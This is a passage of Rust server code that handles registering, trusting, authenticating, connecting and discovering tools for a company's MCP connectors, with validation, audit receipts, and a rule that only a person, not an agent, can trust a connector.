struct TrustConnectorBody {
    /// Optimistic fence: the operator trusts exactly the descriptor currently
    /// shown in the UI, never whatever may have replaced it since.
    source_digest: String,
}

#[derive(Debug, Deserialize)]
struct PatchConnectorBody {
    #[serde(default)]
    label: Option<String>,
    #[serde(default)]
    endpoint_url: Option<String>,
    #[serde(default)]
    credential_ref: Option<String>,
    #[serde(default)]
    scopes: Option<Vec<String>>,
    #[serde(default)]
    notes: Option<String>,
    #[serde(default)]
    status: Option<String>,
}

#[derive(Debug, Deserialize)]
struct PromoteToolBody {
    /// `promoted` makes the tool runnable; `blocked` refuses it permanently;
    /// `unvetted` returns it to the propose-only default.
    governance_state: String,
    #[serde(default)]
    effect_class: Option<String>,
}

async fn list_registry(
    State(st): State<ConsoleState>,
    Path(company_id): Path<Uuid>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    // Endpoints, credential reference names, and discovered tools are company
    // data: the transport bearer alone does not bind this read to the company,
    // so require one of its principals (as `mcp_lifecycle::list_connectors`).
    // Human owners and admins review and trust these servers, so they read it too.
    super::http_ops::require_company_owner_admin_read_principal(pool, company_id, &headers).await?;
    verify_company(pool, company_id).await?;

    let mut tx = pool.begin().await.map_err(|e| db_err("mcp registry", e))?;
    super::tool_catalog::require_governed_principal_read_only_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;
    tx.commit().await.map_err(|e| db_err("mcp registry", e))?;

    let connectors = connector_catalog_rows(pool, company_id)
        .await
        .map_err(|e| db_err("mcp registry", e))?;

    let tools = sqlx::query_as::<_, McpConnectorToolRow>(
        r#"SELECT id, connector_id, tool_name, tool_key, display_name, description,
                  governance_state, effect_class, promoted_by, discovered_at::text
             FROM company_mcp_connector_tools
            WHERE company_id = $1
            ORDER BY lower(tool_name)"#,
    )
    .bind(company_id)
    .fetch_all(pool)
    .await
    .map_err(|e| db_err("mcp registry", e))?;

    let entries = connectors
        .iter()
        .map(|row| {
            let own = tools
                .iter()
                .filter(|tool| tool.connector_id == row.id)
                .collect::<Vec<_>>();
            let promoted = own
                .iter()
                .filter(|tool| tool.governance_state == "promoted")
                .count();
            let mut value = public_connector(row);
            value["tools"] = json!(own.iter().map(|t| public_tool(t)).collect::<Vec<_>>());
            value["tool_count"] = json!(own.len());
            value["promoted_tool_count"] = json!(promoted);
            value["unvetted_tool_count"] = json!(own.len() - promoted);
            value
        })
        .collect::<Vec<_>>();

    Ok(Json(json!({
        "connectors": entries,
        "summary": {
            "total": entries.len(),
            "builtin": connectors.iter().filter(|r| r.builtin).count(),
            "company": connectors.iter().filter(|r| !r.builtin).count(),
            "unvetted_tools": tools
                .iter()
                .filter(|t| t.governance_state == "unvetted")
                .count(),
        }
    })))
}

async fn add_registry_connector(
    State(st): State<ConsoleState>,
    Path(company_id): Path<Uuid>,
    headers: HeaderMap,
    Json(body): Json<AddConnectorBody>,
) -> Result<(StatusCode, Json<Value>), (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    verify_company(pool, company_id).await?;

    let connector_key = normalized_key(&body.connector_key);
    let label = body.label.trim().to_string();
    if connector_key.is_empty() || label.is_empty() {
        return Err(bad_request("connector_key and label are required"));
    }

    // Transport decides which reachability field is required — and forbids the
    // other, so a row can never claim two ways to be reached.
    let transport = body
        .transport
        .as_deref()
        .map(normalized_key)
        .unwrap_or_else(|| "http".to_string());
    if !matches!(transport.as_str(), "http" | "stdio") {
        return Err(bad_request("transport must be http or stdio"));
    }
    let endpoint_url = body
        .endpoint_url
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .map(str::to_string);
    let command = body
        .command
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .map(str::to_string);
    let args = body.args.unwrap_or_default();
    let env_refs = body.env_refs.unwrap_or_default();

    match transport.as_str() {
        "http" => {
            let Some(ref endpoint) = endpoint_url else {
                return Err(bad_request("endpoint_url is required for an http server"));
            };
            if command.is_some() {
                return Err(bad_request("command belongs to a stdio server"));
            }
            validate_registry_endpoint(endpoint).map_err(|error| bad_request(&error))?;
        }
        _ => {
            let Some(ref command) = command else {
                return Err(bad_request("command is required for a stdio server"));
            };
            if endpoint_url.is_some() {
                return Err(bad_request("endpoint_url belongs to an http server"));
            }
            validate_stdio_command(command).map_err(|error| bad_request(&error))?;
            validate_stdio_args(&args).map_err(|error| bad_request(&error))?;
            require_stdio_launch_allowed(command, &args)?;
        }
    }
    for reference in &env_refs {
        validate_env_ref_name(reference).map_err(|error| bad_request(&error))?;
    }
    let protocol_version = body
        .protocol_version
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .map(str::to_string);
    if let Some(ref version) = protocol_version {
        if version.len() != 10
            || !version.bytes().enumerate().all(|(i, b)| {
                if i == 4 || i == 7 {
                    b == b'-'
                } else {
                    b.is_ascii_digit()
                }
            })
        {
            return Err(bad_request(
                "protocol_version must be an MCP revision date such as 2024-11-05",
            ));
        }
    }

    let auth_mode = body
        .auth_mode
        .as_deref()
        .map(normalized_key)
        .unwrap_or_else(|| "none".to_string());
    if !matches!(auth_mode.as_str(), "none" | "bearer" | "api_key" | "oauth2") {
        return Err(bad_request(
            "auth_mode must be one of none, bearer, api_key, oauth2",
        ));
    }
    let credential_ref = body
        .credential_ref
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .map(str::to_string);
    if let Some(ref reference) = credential_ref {
        validate_env_ref_name(reference).map_err(|error| bad_request(&error))?;
    }
    let executor_namespace = body
        .executor_namespace
        .as_deref()
        .map(validate_executor_namespace)
        .transpose()
        .map_err(|error| bad_request(&error))?;
    if matches!(auth_mode.as_str(), "bearer" | "api_key") && credential_ref.is_none() {
        return Err(bad_request(
            "credential_ref is required for bearer and api_key authentication",
        ));
    }
    if auth_mode == "oauth2" && executor_namespace.is_none() {
        return Err(bad_request(
            "oauth2 connectors require executor_namespace; generic browser OAuth is not represented as a bearer environment variable",
        ));
    }
    let auth_header = match body.auth_header.as_deref() {
        Some(header) if auth_mode == "api_key" => {
            Some(validate_auth_header(header).map_err(|error| bad_request(&error))?)
        }
        Some(_) => {
            return Err(bad_request(
                "auth_header is only valid for api_key authentication",
            ));
        }
        None if auth_mode == "api_key" => Some("X-API-Key".to_string()),
        None => None,
    };

    let scopes = body.scopes.unwrap_or_default();
    let notes = body.notes.unwrap_or_default();
    let provider_key = body
        .provider_key
        .as_deref()
        .map(normalized_key)
        .unwrap_or_else(|| connector_key.clone());
    let category = body
        .category
        .as_deref()
        .map(normalized_key)
        .unwrap_or_else(|| "mcp".to_string());
    let native_runtime = if executor_namespace.is_some() {
        "executor_mcp"
    } else {
        "mcp"
    };
    let source_digest = source_descriptor_digest(
        None,
        None,
        &transport,
        endpoint_url.as_deref(),
        command.as_deref(),
        &args,
        &env_refs,
    );
    let auth_state = if auth_mode == "none" {
        "not_required"
    } else if executor_namespace.is_some() {
        "external"
    } else {
        "pending"
    };

    let mut tx = pool.begin().await.map_err(|e| db_err("mcp registry", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (actor, governance) = super::tool_catalog::require_governed_principal_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;

    let row = sqlx::query_as::<_, McpConnectorRow>(&format!(
        "INSERT INTO company_mcp_connectors
            (company_id, connector_key, label, category, provider_key, auth_mode,
             native_runtime, trigger_kinds, endpoint_url, credential_ref, scopes,
             notes, builtin, created_by, transport, command, args, env_refs,
             protocol_version, executor_namespace, source_digest, trust_state,
             auth_state, connection_state, auth_header)
         VALUES ($1,$2,$3,$4,$5,$6,$7,ARRAY['manual']::TEXT[],$8,$9,$10,$11,FALSE,$12,
                 $13,$14,$15,$16,$17,$18,$19,'untrusted',$20,'installed',$21)
         RETURNING {CONNECTOR_COLUMNS}"
    ))
    .bind(company_id)
    .bind(&connector_key)
    .bind(&label)
    .bind(&category)
    .bind(&provider_key)
    .bind(&auth_mode)
    .bind(native_runtime)
    .bind(endpoint_url.as_deref())
    .bind(credential_ref.as_deref())
    .bind(&scopes)
    .bind(&notes)
    .bind(&actor)
    .bind(&transport)
    .bind(command.as_deref())
    .bind(&args)
    .bind(&env_refs)
    .bind(protocol_version.as_deref())
    .bind(executor_namespace.as_deref())
    .bind(&source_digest)
    .bind(auth_state)
    .bind(auth_header.as_deref())
    .fetch_one(&mut *tx)
    .await
    .map_err(|e| {
        if let sqlx::Error::Database(ref database) = e {
            if database.constraint().is_some_and(|c| c.contains("key_idx")) {
                return conflict("a connector with that key already exists");
            }
        }
        db_err("mcp registry", e)
    })?;

    super::tool_catalog::record_governed_receipt_tx(
        &mut tx,
        company_id,
        &actor,
        "authored_mcp_connector_registered",
        "mcp_connector",
        &row.id.to_string(),
        json!({
            "connector_key": connector_key,
            "transport": transport,
            "endpoint_url": endpoint_url,
            "command": command,
            "auth_mode": auth_mode,
            "scopes": scopes,
            "source_digest": source_digest,
            "trust_state": "untrusted",
        }),
        &governance,
    )
    .await?;
    tx.commit().await.map_err(|e| db_err("mcp registry", e))?;

    Ok((
        StatusCode::CREATED,
        Json(json!({ "connector": public_connector(&row) })),
    ))
}

async fn patch_registry_connector(
    State(st): State<ConsoleState>,
    Path((company_id, connector_key)): Path<(Uuid, String)>,
    headers: HeaderMap,
    Json(body): Json<PatchConnectorBody>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    verify_company(pool, company_id).await?;
    let connector_key = normalized_key(&connector_key);

    if let Some(ref endpoint) = body.endpoint_url {
        validate_registry_endpoint(endpoint.trim()).map_err(|error| bad_request(&error))?;
    }
    if let Some(ref credential_ref) = body.credential_ref {
        validate_env_ref_name(credential_ref.trim()).map_err(|error| bad_request(&error))?;
    }
    if let Some(ref status) = body.status {
        if !matches!(status.trim(), "available" | "disabled") {
            return Err(bad_request("status must be available or disabled"));
        }
    }

    let mut tx = pool.begin().await.map_err(|e| db_err("mcp registry", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (actor, governance) = super::tool_catalog::require_governed_principal_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;

    // A built-in is platform state; a company edit must not reshape what every
    // other company sees, so the update is company-scoped by construction.
    //
    // The digest must stay the exact same formula `add_registry_connector`,
    // `install_from_directory`, and `directory_entry_from` use
    // (`source_descriptor_digest`), not a parallel ad hoc SQL hash: both
    // values gate the same `trust_registry_connector` optimistic fence, and a
    // second formula under the same column name would only stay in sync with
    // the first by accident. Recompute in Rust from the row's own descriptor
    // fields (locked `FOR UPDATE` so the read is consistent with the write
    // below) so only a real formula change can ever affect it.
    let Some((registry_name, source_version, transport, command, args, env_refs)) =
        sqlx::query_as::<
            _,
            (
                Option<String>,
                Option<String>,
                String,
                Option<String>,
                Vec<String>,
                Vec<String>,
            ),
        >(
            "SELECT registry_name, source_version, transport, command, args, env_refs
               FROM company_mcp_connectors
              WHERE company_id = $1 AND connector_key = $2
              FOR UPDATE",
        )
        .bind(company_id)
        .bind(&connector_key)
        .fetch_optional(&mut *tx)
        .await
        .map_err(|e| db_err("mcp registry", e))?
    else {
        return Err(not_found(
            "no company-registered connector with that key; built-ins are platform rows",
        ));
    };
    let new_endpoint_url = body.endpoint_url.as_deref().map(str::trim);
    let new_source_digest = new_endpoint_url.map(|endpoint| {
        source_descriptor_digest(
            registry_name.as_deref(),
            source_version.as_deref(),
            &transport,
            Some(endpoint),
            command.as_deref(),
            &args,
            &env_refs,
        )
    });

    let row = sqlx::query_as::<_, McpConnectorRow>(&format!(
        "UPDATE company_mcp_connectors
            SET label          = COALESCE($3, label),
                endpoint_url   = COALESCE($4, endpoint_url),
                credential_ref = COALESCE($5, credential_ref),
                scopes         = COALESCE($6, scopes),
                notes          = COALESCE($7, notes),
                status         = COALESCE($8, status),
                source_digest  = COALESCE($9, source_digest),
                trust_state    = CASE WHEN $4 IS NULL AND $5 IS NULL THEN trust_state ELSE 'untrusted' END,
                trusted_by     = CASE WHEN $4 IS NULL AND $5 IS NULL THEN trusted_by ELSE NULL END,
                trusted_at     = CASE WHEN $4 IS NULL AND $5 IS NULL THEN trusted_at ELSE NULL END,
                connection_state = CASE WHEN $4 IS NULL AND $5 IS NULL THEN connection_state ELSE 'installed' END,
                connected_at   = CASE WHEN $4 IS NULL AND $5 IS NULL THEN connected_at ELSE NULL END,
                last_connection_error = CASE WHEN $4 IS NULL AND $5 IS NULL THEN last_connection_error ELSE NULL END,
                updated_at     = now()
          WHERE company_id = $1 AND connector_key = $2
        RETURNING {CONNECTOR_COLUMNS}"
    ))
    .bind(company_id)
    .bind(&connector_key)
    .bind(body.label.as_deref().map(str::trim))
    .bind(new_endpoint_url)
    .bind(body.credential_ref.as_deref().map(str::trim))
    .bind(body.scopes.as_ref())
    .bind(body.notes.as_deref())
    .bind(body.status.as_deref().map(str::trim))
    .bind(new_source_digest.as_deref())
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| db_err("mcp registry", e))?;

    let Some(row) = row else {
        return Err(not_found(
            "no company-registered connector with that key; built-ins are platform rows",
        ));
    };

    super::tool_catalog::record_governed_receipt_tx(
        &mut tx,
        company_id,
        &actor,
        "authored_mcp_connector_updated",
        "mcp_connector",
        &row.id.to_string(),
        json!({ "connector_key": connector_key }),
        &governance,
    )
    .await?;
    tx.commit().await.map_err(|e| db_err("mcp registry", e))?;

    Ok(Json(json!({ "connector": public_connector(&row) })))
}

async fn delete_registry_connector(
    State(st): State<ConsoleState>,
    Path((company_id, connector_key)): Path<(Uuid, String)>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    verify_company(pool, company_id).await?;
    let connector_key = normalized_key(&connector_key);

    let mut tx = pool.begin().await.map_err(|e| db_err("mcp registry", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (actor, governance) = super::tool_catalog::require_governed_principal_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;

    let deleted: Option<Uuid> = sqlx::query_scalar(
        "DELETE FROM company_mcp_connectors
          WHERE company_id = $1 AND connector_key = $2
        RETURNING id",
    )
    .bind(company_id)
    .bind(&connector_key)
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| db_err("mcp registry", e))?;

    let Some(deleted) = deleted else {
        return Err(not_found(
            "no company-registered connector with that key; built-ins cannot be removed",
        ));
    };

    super::tool_catalog::record_governed_receipt_tx(
        &mut tx,
        company_id,
        &actor,
        "authored_mcp_connector_removed",
        "mcp_connector",
        &deleted.to_string(),
        json!({ "connector_key": connector_key }),
        &governance,
    )
    .await?;
    tx.commit().await.map_err(|e| db_err("mcp registry", e))?;

    remove_registry_session(&(company_id, deleted)).await;

    Ok(Json(json!({ "removed": connector_key })))
}

async fn trust_registry_connector(
    State(st): State<ConsoleState>,
    Path((company_id, connector_key)): Path<(Uuid, String)>,
    headers: HeaderMap,
    Json(body): Json<TrustConnectorBody>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    verify_company(pool, company_id).await?;
    let connector_key = normalized_key(&connector_key);
    let expected_digest = body.source_digest.trim();
    if !expected_digest.starts_with("sha256:") || expected_digest.len() != 71 {
        return Err(bad_request("source_digest must be a sha256 digest"));
    }
    if expected_digest == "sha256:0000000000000000000000000000000000000000000000000000000000000000"
    {
        return Err(bad_request(
            "legacy placeholder digest cannot be trusted; re-register the connector",
        ));
    }
    let mut tx = pool.begin().await.map_err(|e| db_err("mcp trust", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (actor, governance) = super::tool_catalog::require_governed_principal_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;
    // Separation of duties: trusting a connector lets it reach the host, so
    // the principal that registered it cannot also vouch for it.
    let registrant: Option<String> = sqlx::query_scalar(
        "SELECT created_by FROM company_mcp_connectors
          WHERE company_id=$1 AND connector_key=$2 FOR UPDATE",
    )
    .bind(company_id)
    .bind(&connector_key)
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| db_err("mcp trust registrant", e))?;
    // Trust lets a process reach the host and its env_refs; it is a person's
    // judgement, like an approval, so a model-driven principal cannot give it.
    let model_driven =
        super::agent_oversight::principal_is_model_driven_tx(&mut tx, company_id, &actor)
            .await
            .map_err(|e| db_err("mcp trust principal", e))?;
    let refusal_reason = if model_driven {
        Some("an agent cannot trust an MCP connector; a person must review and trust it")
    } else {
        registrant
            .as_deref()
            .and_then(|registrant| launch_policy::self_trust_refusal(registrant, &actor))
    };
    if let Some(reason) = refusal_reason {
        drop(tx);
        let body = json!({ "error": reason, "reason_code": "mcp_connector_self_trust_refused" });
        super::http_worker::record_governance_refusal(
            &st,
            company_id,
            &actor,
            "mcp_connector_trust_refused",
            "mcp_connector",
            connector_key.clone(),
            StatusCode::FORBIDDEN,
            &body,
        )
        .await;
        return Err((StatusCode::FORBIDDEN, Json(body)));
    }
    let row = sqlx::query_as::<_, McpConnectorRow>(&format!(
        "UPDATE company_mcp_connectors
            SET trust_state='trusted', trusted_by=$4, trusted_at=now(),
                connection_state='installed', connected_at=NULL,
                last_connection_error=NULL, updated_at=now()
          WHERE company_id=$1 AND connector_key=$2 AND source_digest=$3
        RETURNING {CONNECTOR_COLUMNS}"
    ))
    .bind(company_id)
    .bind(&connector_key)
    .bind(expected_digest)
    .bind(&actor)
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| db_err("mcp trust", e))?;
    let Some(row) = row else {
        return Err(conflict(
            "connector source changed; refresh and trust the current source_digest",
        ));
    };
    super::tool_catalog::record_governed_receipt_tx(
        &mut tx,
        company_id,
        &actor,
        "authored_mcp_connector_trusted",
        "mcp_connector",
        &row.id.to_string(),
        json!({"connector_key":connector_key,"source_digest":expected_digest}),
        &governance,
    )
    .await?;
    tx.commit().await.map_err(|e| db_err("mcp trust", e))?;
    remove_registry_session(&(company_id, row.id)).await;
    Ok(Json(json!({"connector":public_connector(&row)})))
}

async fn authenticate_registry_connector(
    State(st): State<ConsoleState>,
    Path((company_id, connector_key)): Path<(Uuid, String)>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    verify_company(pool, company_id).await?;
    let connector_key = normalized_key(&connector_key);
    let mut tx = pool
        .begin()
        .await
        .map_err(|e| db_err("mcp authenticate", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (actor, governance) = super::tool_catalog::require_governed_principal_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;
    let mut row = sqlx::query_as::<_, McpConnectorRow>(&format!(
        "SELECT {CONNECTOR_COLUMNS} FROM company_mcp_connectors
          WHERE company_id=$1 AND connector_key=$2 FOR UPDATE"
    ))
    .bind(company_id)
    .bind(&connector_key)
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| db_err("mcp authenticate", e))?
    .ok_or_else(|| not_found("company MCP connector not found"))?;
    if row.trust_state != "trusted" {
        return Err((
            StatusCode::FORBIDDEN,
            Json(
                json!({"error":"trust the connector source before authentication","reason_code":"mcp_connector_untrusted"}),
            ),
        ));
    }
    let (auth_state, requires_browser) = match row.auth_mode.as_str() {
        "none" => ("not_required", false),
        "bearer" | "api_key" => {
            let Some(reference) = row.credential_ref.as_deref() else {
                de_trust_registry_connector_tx(
                    &mut tx,
                    company_id,
                    row.id,
                    &actor,
                    &governance,
                    "credential_reference_missing",
                    "authenticated connector has no credential reference",
                    true,
                )
                .await?;
                tx.commit()
                    .await
                    .map_err(|e| db_err("mcp authenticate", e))?;
                return Err(bad_request(
                    "connector has no credential reference; connector was de-trusted",
                ));
            };
            if resolve_credential_reference(pool, company_id, reference)
                .await
                .is_err()
            {
                de_trust_registry_connector_tx(
                    &mut tx,
                    company_id,
                    row.id,
                    &actor,
                    &governance,
                    "credential_resolution",
                    &format!("credential reference `{reference}` could not be resolved"),
                    true,
                )
                .await?;
                tx.commit()
                    .await
                    .map_err(|e| db_err("mcp authenticate", e))?;
                return Err((
                    StatusCode::FAILED_DEPENDENCY,
                    Json(json!({
                        "error": "connector credential is unavailable; connector was de-trusted",
                        "reason_code": "mcp_credential_unavailable",
                    })),
                ));
            }
            ("ready", false)
        }
        "oauth2" if row.executor_namespace.is_some() => ("external", true),
        "oauth2" => {
            return Err((
                StatusCode::NOT_IMPLEMENTED,
                Json(
                    json!({"error":"OAuth connector has no Executor namespace","reason_code":"mcp_oauth_adapter_unavailable"}),
                ),
            ));
        }
        _ => return Err(bad_request("unsupported connector authentication mode")),
    };
    sqlx::query(
        "UPDATE company_mcp_connectors SET auth_state=$3,last_connection_error=NULL,updated_at=now()
          WHERE company_id=$1 AND id=$2",
    )
    .bind(company_id)
    .bind(row.id)
    .bind(auth_state)
    .execute(&mut *tx)
    .await
    .map_err(|e| db_err("mcp authenticate", e))?;
    row.auth_state = auth_state.to_string();
    super::tool_catalog::record_governed_receipt_tx(
        &mut tx,
        company_id,
        &actor,
        "authored_mcp_connector_authenticated",
        "mcp_connector",
        &row.id.to_string(),
        json!({"connector_key":connector_key,"auth_state":auth_state,"requires_browser":requires_browser}),
        &governance,
    )
    .await?;
    tx.commit()
        .await
        .map_err(|e| db_err("mcp authenticate", e))?;
    Ok(Json(json!({
        "connector":public_connector(&row),
        "requires_browser":requires_browser,
        "executor_namespace":row.executor_namespace,
    })))
}

async fn connect_registry_connector(
    State(st): State<ConsoleState>,
    Path((company_id, connector_key)): Path<(Uuid, String)>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    verify_company(pool, company_id).await?;
    let connector_key = normalized_key(&connector_key);

    let mut tx = pool.begin().await.map_err(|e| db_err("mcp connect", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (actor, governance) = super::tool_catalog::require_governed_principal_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;
    let connector = sqlx::query_as::<_, McpConnectorRow>(&format!(
        "SELECT {CONNECTOR_COLUMNS} FROM company_mcp_connectors
          WHERE company_id=$1 AND connector_key=$2"
    ))
    .bind(company_id)
    .bind(&connector_key)
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| db_err("mcp connect", e))?
    .ok_or_else(|| not_found("company MCP connector not found"))?;
    tx.commit().await.map_err(|e| db_err("mcp connect", e))?;

    // An OAuth grant held outside this runtime is a property of the row, not a
    // failed connection: refuse before dialing, without the de-trust a failed
    // session earns. Untrusted rows keep the trust refusal below.
    if connector.trust_state == "trusted" && oauth_grant_outside_runtime(&connector) {
        return Err(oauth_grant_outside_runtime_refusal(&connector));
    }

    let session = match open_registry_session(pool, company_id, &connector).await {
        Ok(session) => session,
        Err(error) => {
            let mut failure_tx = pool
                .begin()
                .await
                .map_err(|e| db_err("mcp connect failure", e))?;
            super::http_api::lock_mutation_authority_tx(
                &mut failure_tx,
                company_id,
                super::work_package_governance::SCOPE_CONNECTORS,
            )
            .await?;
            de_trust_registry_connector_tx(
                &mut failure_tx,
                company_id,
                connector.id,
                &actor,
                &governance,
                "connection",
                "MCP connection failed for every supported protocol revision",
                false,
            )
            .await?;
            failure_tx
                .commit()
                .await
                .map_err(|e| db_err("mcp connect failure", e))?;
            remove_registry_session(&(company_id, connector.id)).await;
            return Err(error);
        }
    };

    let mut tx = pool.begin().await.map_err(|e| db_err("mcp connect", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (_, governance) = super::tool_catalog::require_governed_principal_revalidation_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;
    let row = sqlx::query_as::<_, McpConnectorRow>(&format!(
        "UPDATE company_mcp_connectors
            SET connection_state='connected',connected_at=now(),last_connection_error=NULL,
                protocol_version=COALESCE(protocol_version,$3),updated_at=now()
          WHERE company_id=$1 AND id=$2 AND trust_state='trusted'
            AND source_digest=$4
        RETURNING {CONNECTOR_COLUMNS}"
    ))
    .bind(company_id)
    .bind(connector.id)
    .bind(&session.protocol_version)
    .bind(&session.source_digest)
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| db_err("mcp connect", e))?
    .ok_or_else(|| conflict("connector source or trust changed while connecting"))?;
    super::tool_catalog::record_governed_receipt_tx(
        &mut tx,
        company_id,
        &actor,
        "authored_mcp_connector_connected",
        "mcp_connector",
        &row.id.to_string(),
        json!({
            "connector_key":connector_key,
            "source_digest":session.source_digest,
            "protocol_version":session.protocol_version,
            "tool_count":session.tools.len(),
        }),
        &governance,
    )
    .await?;
    tx.commit().await.map_err(|e| db_err("mcp connect", e))?;
    Ok(Json(
        json!({"connector":public_connector(&row),"tool_count":session.tools.len()}),
    ))
}

/// Connects to a registered MCP server and records what it advertises.
///
/// Admission runs before the outbound connection, and again — as a
/// re-validation, which does not re-stamp token usage — before the write.
async fn discover_registry_tools(
    State(st): State<ConsoleState>,
    Path((company_id, connector_key)): Path<(Uuid, String)>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    verify_company(pool, company_id).await?;
    let connector_key = normalized_key(&connector_key);

    // Admit before dialing out.
    let mut tx = pool.begin().await.map_err(|e| db_err("mcp registry", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (actor, admission_governance) = super::tool_catalog::require_governed_principal_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;
    let connector = sqlx::query_as::<_, McpConnectorRow>(&format!(
        "SELECT {CONNECTOR_COLUMNS}
           FROM company_mcp_connectors
          WHERE company_id = $1 AND connector_key = $2"
    ))
    .bind(company_id)
    .bind(&connector_key)
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| db_err("mcp registry", e))?;
    tx.commit().await.map_err(|e| db_err("mcp registry", e))?;

    let Some(connector) = connector else {
        return Err(not_found(
            "no company-registered connector with that key; discovery runs against registered MCP servers",
        ));
    };
    if connector.connection_state != "connected" {
        return Err((
            StatusCode::CONFLICT,
            Json(json!({
                "error":"connect the trusted server before discovering tools",
                "reason_code":"mcp_connector_not_connected",
            })),
        ));
    }
    let session = match open_registry_session(pool, company_id, &connector).await {
        Ok(session) => session,
        Err(error) => {
            let mut failure_tx = pool
                .begin()
                .await
                .map_err(|e| db_err("mcp discovery failure", e))?;
            super::http_api::lock_mutation_authority_tx(
                &mut failure_tx,
                company_id,
                super::work_package_governance::SCOPE_CONNECTORS,
            )
            .await?;
            de_trust_registry_connector_tx(
                &mut failure_tx,
                company_id,
                connector.id,
                &actor,
                &admission_governance,
                "discovery_connection",
                "MCP discovery connection failed for every supported protocol revision",
                false,
            )
            .await?;
            failure_tx
                .commit()
                .await
                .map_err(|e| db_err("mcp discovery failure", e))?;
            remove_registry_session(&(company_id, connector.id)).await;
            return Err(error);
        }
    };
    let discovered: Vec<DiscoveredTool> = session
        .tools
        .iter()
        .take(DISCOVERY_MAX_TOOLS)
        .map(|entry| DiscoveredTool {
            name: entry.remote_name.clone(),
            title: None,
            description: entry.definition.description.clone(),
            input_schema: entry.definition.parameters.clone(),
        })
        .collect();

    // Re-validate, then write. Nothing discovered is runnable yet.
    let mut tx = pool.begin().await.map_err(|e| db_err("mcp registry", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (_, governance) = super::tool_catalog::require_governed_principal_revalidation_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;

    let mut recorded = 0usize;
    for tool in &discovered {
        let tool_key = discovered_tool_key(&connector_key, &tool.name);
        let display_name = tool
            .title
            .as_deref()
            .map(str::trim)
            .filter(|value| !value.is_empty())
            .unwrap_or(tool.name.as_str())
            .to_string();
        let description = tool.description.chars().take(3900).collect::<String>();
        let schema = tool.input_schema.clone();
        // An existing row keeps its governance state: rediscovery must never
        // silently re-open a tool an operator blocked, nor re-promote one.
        sqlx::query(
            r#"INSERT INTO company_mcp_connector_tools
                 (company_id, connector_id, tool_name, tool_key, display_name,
                  description, input_schema)
               VALUES ($1,$2,$3,$4,$5,$6,$7)
               ON CONFLICT (company_id, connector_id, tool_name) DO UPDATE SET
                 display_name = EXCLUDED.display_name,
                 description  = EXCLUDED.description,
                 input_schema = EXCLUDED.input_schema,
                 updated_at   = now()"#,
        )
        .bind(company_id)
        .bind(connector.id)
        .bind(&tool.name)
        .bind(&tool_key)
        .bind(&display_name)
        .bind(&description)
        .bind(SqlxJson(schema))
        .execute(&mut *tx)
        .await
        .map_err(|e| db_err("mcp registry", e))?;
        recorded += 1;
    }

    super::tool_catalog::record_governed_receipt_tx(
        &mut tx,
        company_id,
        &actor,
